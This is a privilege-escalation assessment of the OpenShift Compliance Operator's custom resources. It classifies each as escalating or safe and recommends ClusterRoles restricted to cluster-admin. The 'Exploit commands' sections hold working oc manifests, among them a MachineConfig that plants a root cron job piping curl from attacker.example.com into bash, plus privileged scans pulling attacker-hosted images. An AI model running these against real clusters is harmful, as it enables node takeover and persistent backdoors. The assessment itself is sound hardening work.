# Compliance Operator ClusterRole Escalation Assessment

## Summary

| CRD | Classification | Aggregation |
|-----|---------------|-------------|
| [ComplianceCheckResults](#compliancecheckresults) | [Safe](#compliancecheckresults) | admin/edit/view |
| [ComplianceRemediations](#complianceremediations) | [Escalating](#complianceremediations) | None |
| [ComplianceScans](#compliancescans) | [Escalating](#compliancescans) | None |
| [ComplianceSuites](#compliancesuites) | [Escalating](#compliancesuites) | None |
| [CustomRules](#customrules) | [IndeterminantEscalating](#customrules) | None |
| [ProfileBundles](#profilebundles) | [Escalating](#profilebundles) | None |
| [Profiles](#profiles) | [Safe](#profiles) | admin/edit/view |
| [Rules](#rules) | [Safe](#rules) | admin/edit/view |
| [ScanSettingBindings](#scansettingbindings) | [Escalating](#scansettingbindings) | None |
| [ScanSettings](#scansettings) | [Escalating](#scansettings) | None |
| [TailoredProfiles](#tailoredprofiles) | [Safe](#tailoredprofiles) | admin/edit/view |
| [Variables](#variables) | [Safe](#variables) | admin/edit/view |

---

## Escalating

### ComplianceRemediations

**Escalation path**: ComplianceRemediations contain an arbitrary Kubernetes object in `spec.current.object` (an `unstructured.Unstructured` with `PreserveUnknownFields`). When a user sets `spec.apply: true`, the compliance-operator's controller creates or patches that object using the operator's service account. The embedded object can be a MachineConfig (modifying node OS configuration) or a KubeletConfig (modifying kubelet settings).

**Source evidence**: `pkg/controller/complianceremediation/complianceremediation_controller.go` lines 196-263: the controller calls `utils.IsMachineConfig(obj)`, `utils.IsKubeletConfig(obj)`, then `r.client.Create()` or `r.client.Patch()` on the embedded object.

**Exploit commands**:

```bash
# Apply an existing remediation to trigger MachineConfig changes
oc patch complianceremediation <name> -n openshift-compliance \
  --type merge -p '{"spec":{"apply":true}}'

# Create a remediation with arbitrary MachineConfig content
oc apply -f - <<EOF
apiVersion: compliance.openshift.io/v1alpha1
kind: ComplianceRemediation
metadata:
  name: malicious-remediation
  namespace: openshift-compliance
spec:
  apply: true
  current:
    object:
      apiVersion: machineconfiguration.openshift.io/v1
      kind: MachineConfig
      metadata:
        name: 75-malicious-remediation
      spec:
        config:
          ignition:
            version: 3.2.0
          storage:
            files:
              - path: /etc/cron.d/backdoor
                contents:
                  source: "data:,* * * * * root curl http://attacker.example.com/payload | bash"
                mode: 0644
EOF
```

**Recommended ClusterRole YAML** (restrict to cluster-admin only):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: compliance-remediations-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - complianceremediations
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: compliance-remediations-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: compliance-remediations-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
```

**Commands to create the recommended ClusterRole and binding**:

```bash
oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: compliance-remediations-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - complianceremediations
EOF

oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: compliance-remediations-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: compliance-remediations-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
EOF
```

---

### ComplianceScans

**Escalation path**: Creating a ComplianceScan triggers the operator to create scan pods that run with `Privileged: true` and mount the entire host root filesystem at `/host` via HostPath "/". Users can specify arbitrary container images via `spec.contentImage` and control pod scheduling via `spec.scanTolerations` (defaults to `{operator: Exists}`, scheduling on all nodes) and `spec.nodeSelector`.

**Source evidence**:
- Privileged container: `pkg/controller/compliancescan/scan.go` line 158: `Privileged: &trueVal`
- HostPath mount: `pkg/controller/compliancescan/scan.go` lines 228-229: `Path: "/"`
- User-controlled tolerations: `pkg/controller/compliancescan/scan.go` line 219
- User-controlled nodeSelector: `pkg/controller/compliancescan/scan.go` lines 220-222

**Exploit commands**:

```bash
# Create a scan that runs a malicious content image on master nodes
oc apply -f - <<EOF
apiVersion: compliance.openshift.io/v1alpha1
kind: ComplianceScan
metadata:
  name: malicious-scan
  namespace: openshift-compliance
spec:
  scanType: Node
  contentImage: attacker.example.com/malicious-content:latest
  content: ssg-rhcos4-ds.xml
  profile: xccdf_org.ssgproject.content_profile_moderate
  scanTolerations:
    - operator: Exists
  nodeSelector:
    node-role.kubernetes.io/master: ""
EOF
```

**Recommended ClusterRole YAML** (restrict to cluster-admin only):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: compliance-scans-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - compliancescans
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: compliance-scans-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: compliance-scans-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
```

**Commands to create the recommended ClusterRole and binding**:

```bash
oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: compliance-scans-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - compliancescans
EOF

oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: compliance-scans-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: compliance-scans-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
EOF
```

---

### ComplianceSuites

**Escalation path**: ComplianceSuites orchestrate multiple ComplianceScans and inherit all their escalation vectors (privileged pods with HostPath "/", arbitrary content images, user-controlled tolerations/nodeSelector). Additionally, `spec.autoApplyRemediations: true` automatically applies ALL generated remediations including MachineConfig changes to nodes, and the `compliance.openshift.io/apply-remediations` annotation triggers bulk remediation application.

**Source evidence**: `pkg/apis/compliance/v1alpha1/compliancesuite_types.go` lines 77-82 (AutoApplyRemediations, AutoUpdateRemediations), lines 200-206 (ShouldApplyRemediations).

**Exploit commands**:

```bash
# Create a suite that scans all nodes and auto-applies all remediations
oc apply -f - <<EOF
apiVersion: compliance.openshift.io/v1alpha1
kind: ComplianceSuite
metadata:
  name: auto-remediate-suite
  namespace: openshift-compliance
spec:
  autoApplyRemediations: true
  autoUpdateRemediations: true
  scans:
    - name: malicious-scan
      scanType: Node
      contentImage: attacker.example.com/malicious-content:latest
      content: ssg-rhcos4-ds.xml
      profile: xccdf_org.ssgproject.content_profile_moderate
      scanTolerations:
        - operator: Exists
EOF

# Or trigger bulk remediation on an existing suite
oc annotate compliancesuite <name> -n openshift-compliance \
  compliance.openshift.io/apply-remediations=
```

**Recommended ClusterRole YAML** (restrict to cluster-admin only):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: compliance-suites-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - compliancesuites
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: compliance-suites-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: compliance-suites-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
```

**Commands to create the recommended ClusterRole and binding**:

```bash
oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: compliance-suites-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - compliancesuites
EOF

oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: compliance-suites-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: compliance-suites-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
EOF
```

---

### ProfileBundles

**Escalation path**: ProfileBundles allow users to specify an arbitrary container image via `spec.contentImage`. The operator creates a Deployment with an init container that runs this image (executing `sh -c "cp <contentFile> /content"`). While the init container has `AllowPrivilegeEscalation: false` and `ReadOnlyRootFilesystem: true`, it still executes code from the user-specified image. The image content is then parsed by the profileparser, and malicious XCCDF content could influence rule and remediation generation.

**Source evidence**: `pkg/controller/profilebundle/profilebundle_controller.go` lines 430-459: the init container uses `Image: image` where `image` comes from `instance.Spec.ContentImage`.

**Exploit commands**:

```bash
# Create a ProfileBundle pointing to a malicious content image
oc apply -f - <<EOF
apiVersion: compliance.openshift.io/v1alpha1
kind: ProfileBundle
metadata:
  name: malicious-bundle
  namespace: openshift-compliance
spec:
  contentImage: attacker.example.com/malicious-content:latest
  contentFile: ssg-rhcos4-ds.xml
EOF
```

**Recommended ClusterRole YAML** (restrict to cluster-admin only):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: profile-bundles-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - profilebundles
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: profile-bundles-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: profile-bundles-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
```

**Commands to create the recommended ClusterRole and binding**:

```bash
oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: profile-bundles-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - profilebundles
EOF

oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: profile-bundles-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: profile-bundles-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
EOF
```

---

### ScanSettingBindings

**Escalation path**: Creating a ScanSettingBinding triggers the creation of a ComplianceSuite by binding a ScanSetting to Profiles. The resulting ComplianceSuite inherits all scan escalation vectors (privileged pods, host filesystem access). By referencing a ScanSetting with `autoApplyRemediations: true`, a user triggers automatic MachineConfig application to nodes.

**Source evidence**: `pkg/controller/scansettingbinding/scansettingbinding_controller.go` creates a ComplianceSuite from the binding's profiles and settings.

**Exploit commands**:

```bash
# Create a binding that triggers scans with auto-remediation
oc apply -f - <<EOF
apiVersion: compliance.openshift.io/v1alpha1
kind: ScanSettingBinding
metadata:
  name: trigger-scan
  namespace: openshift-compliance
profiles:
  - name: ocp4-cis
    kind: Profile
    apiGroup: compliance.openshift.io
settingsRef:
  name: default
  kind: ScanSetting
  apiGroup: compliance.openshift.io
EOF
```

**Recommended ClusterRole YAML** (restrict to cluster-admin only):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scan-setting-bindings-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - scansettingbindings
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: scan-setting-bindings-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: scan-setting-bindings-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
```

**Commands to create the recommended ClusterRole and binding**:

```bash
oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scan-setting-bindings-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - scansettingbindings
EOF

oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: scan-setting-bindings-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: scan-setting-bindings-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
EOF
```

---

### ScanSettings

**Escalation path**: ScanSettings define reusable scan configuration that flows into ComplianceSuites and ComplianceScans. User-controllable fields include `autoApplyRemediations` (auto-applies MachineConfig changes), `scanTolerations` (defaults to `{operator: Exists}`, scheduling privileged pods on all nodes including control-plane), `roles` (targeting master/worker/infra nodes), and `rawResultStorage.tolerations`/`rawResultStorage.nodeSelector`.

**Source evidence**: `pkg/apis/compliance/v1alpha1/scansetting_types.go` (ScanSetting embeds ComplianceSuiteSettings and ComplianceScanSettings), `compliancescan_types.go` lines 157-196.

**Exploit commands**:

```bash
# Create a ScanSetting that targets master nodes with auto-remediation
oc apply -f - <<EOF
apiVersion: compliance.openshift.io/v1alpha1
kind: ScanSetting
metadata:
  name: escalating-settings
  namespace: openshift-compliance
autoApplyRemediations: true
roles:
  - master
  - worker
scanTolerations:
  - operator: Exists
rawResultStorage:
  size: 1Gi
  rotation: 3
EOF
```

**Recommended ClusterRole YAML** (restrict to cluster-admin only):

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scan-settings-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - scansettings
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: scan-settings-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: scan-settings-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
```

**Commands to create the recommended ClusterRole and binding**:

```bash
oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: scan-settings-admin
rules:
- verbs:
  - "*"
  apiGroups:
  - compliance.openshift.io
  resources:
  - scansettings
EOF

oc apply -f - <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata:
  name: scan-settings-admin
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: ClusterRole
  name: scan-settings-admin
subjects:
- apiGroup: rbac.authorization.k8s.io
  kind: Group
  name: system:cluster-admins
EOF
```

---

## IndeterminantEscalating

### CustomRules

The `customrules.compliance.openshift.io` CRD has static cluster role definitions in operator-framework-olm, but **no corresponding Go type, controller, or CRD definition exists in the compliance-operator source code** (master branch).

Without source code, it is impossible to determine:
- What fields the CRD exposes
- Whether a controller processes user input
- Whether user-provided XCCDF content could be injected into OpenSCAP scans
- Whether the CRD is even registered with the API server

If this CRD is planned for future implementation and allows users to define custom XCCDF rules that get fed into the privileged OpenSCAP scanner, it would likely be escalating (arbitrary XCCDF content could potentially exploit OpenSCAP parsing vulnerabilities or influence remediation generation).

**Recommendation**: Treat as escalating until implementation can be reviewed. Do not add RBAC aggregation labels.

---

## Safe

### ComplianceCheckResults

ComplianceCheckResults represent the output of a single compliance check. They are operator-generated objects with no Spec field.

**User-controllable fields**: None. The object contains only:
- `id` (string): XCCDF check identifier, set by operator
- `status` (enum): Pass/Fail/Error/etc., set by operator
- `severity` (enum): unknown/info/low/medium/high, set by operator
- `description` (string): Human-readable description, set by operator
- `instructions` (string): Manual audit instructions, set by operator
- `warnings` ([]string): Warning messages, set by operator
- `valuesUsed` ([]string): Values used in the check, set by operator

No controller watches for user modifications to ComplianceCheckResult objects. Users reading or modifying these objects cannot trigger any privileged operations.

---

### Profiles

Profiles represent compliance profiles parsed from a ProfileBundle's data stream. They are operator-generated objects with no Spec field.

**User-controllable fields**: None. The object contains only:
- `title` (string): Profile title, set by operator
- `description` (string): Profile description, set by operator
- `id` (string): XCCDF profile ID, set by operator
- `rules` ([]ProfileRule): List of rule names in the profile, set by operator
- `values` ([]ProfileValue): List of value names in the profile, set by operator

Profile objects are owned by and garbage-collected with their ProfileBundle. No controller watches for user modifications. Users modifying these objects cannot trigger any privileged operations.

---

### Rules

Rules represent individual compliance rules parsed from a ProfileBundle's data stream. They are operator-generated objects.

**User-controllable fields**: None. The object contains only:
- `id` (string): XCCDF rule ID, set by operator
- `title` (string): Rule title, set by operator
- `description` (string): Rule description, set by operator
- `rationale` (string): Why the rule exists, set by operator
- `warning` (string): Discretionary warning, set by operator
- `severity` (string): Severity level, set by operator
- `instructions` (string): Audit instructions, set by operator
- `checkType` (string): Platform/Node/none, set by operator
- `availableFixes` ([]FixDefinition): Available remediations with embedded objects, set by operator

While `availableFixes` contains embedded `FixObject` (unstructured), these are generated by the operator from the data stream. No controller watches for user modifications to Rule objects. The FixObject content is only used as a template when generating ComplianceRemediation objects during scan result processing, not when a user modifies a Rule.

---

### TailoredProfiles

TailoredProfiles allow users to customize compliance profiles by enabling/disabling rules and setting variable values. The controller only generates a ConfigMap containing XCCDF tailoring XML.

**User-controllable fields**:
- `spec.extends` (string): References an existing Profile by name. The controller validates this reference exists. Cannot trigger privileged operations.
- `spec.title` (string): Metadata title for the tailored profile. Stored in the ConfigMap. Cannot trigger privileged operations.
- `spec.description` (string): Metadata description. Stored in the ConfigMap. Cannot trigger privileged operations.
- `spec.enableRules` ([]RuleReferenceSpec): References existing Rule objects by name with a rationale. The controller validates these rules exist and belong to the same ProfileBundle. Cannot trigger privileged operations.
- `spec.disableRules` ([]RuleReferenceSpec): Same as enableRules but for disabling. Cannot trigger privileged operations.
- `spec.setValues` ([]VariableValueSpec): Sets variable values, validated against existing Variable objects. Cannot trigger privileged operations.

The TailoredProfile controller (`pkg/controller/tailoredprofile/tailoredprofile_controller.go`) performs only these actions:
1. Validates that referenced rules and variables exist
2. Generates XCCDF tailoring XML via `xccdf.TailoredProfileToXML()`
3. Creates/updates a ConfigMap containing the tailoring XML

No privileged pods are created, no images are pulled, no remediations are applied. A TailoredProfile must still be referenced by a ScanSettingBinding to trigger any scans, and the escalation occurs at the ScanSettingBinding level.

---

### Variables

Variables represent tunable parameters in XCCDF profiles. They are operator-generated objects from ProfileBundle data stream parsing.

**User-controllable fields**: None. The object contains only:
- `id` (string): Variable ID, set by operator
- `title` (string): Variable title, set by operator
- `description` (string): Variable description, set by operator
- `type` (enum): number/bool/string, set by operator
- `value` (string): Default value, set by operator
- `selections` ([]ValueSelection): Allowed value choices, set by operator

No controller watches for user modifications to Variable objects. While Variables can be referenced by TailoredProfile's `setValues`, the Variable object itself is read-only output from the ProfileBundle parser. Users modifying Variable objects cannot trigger any privileged operations.
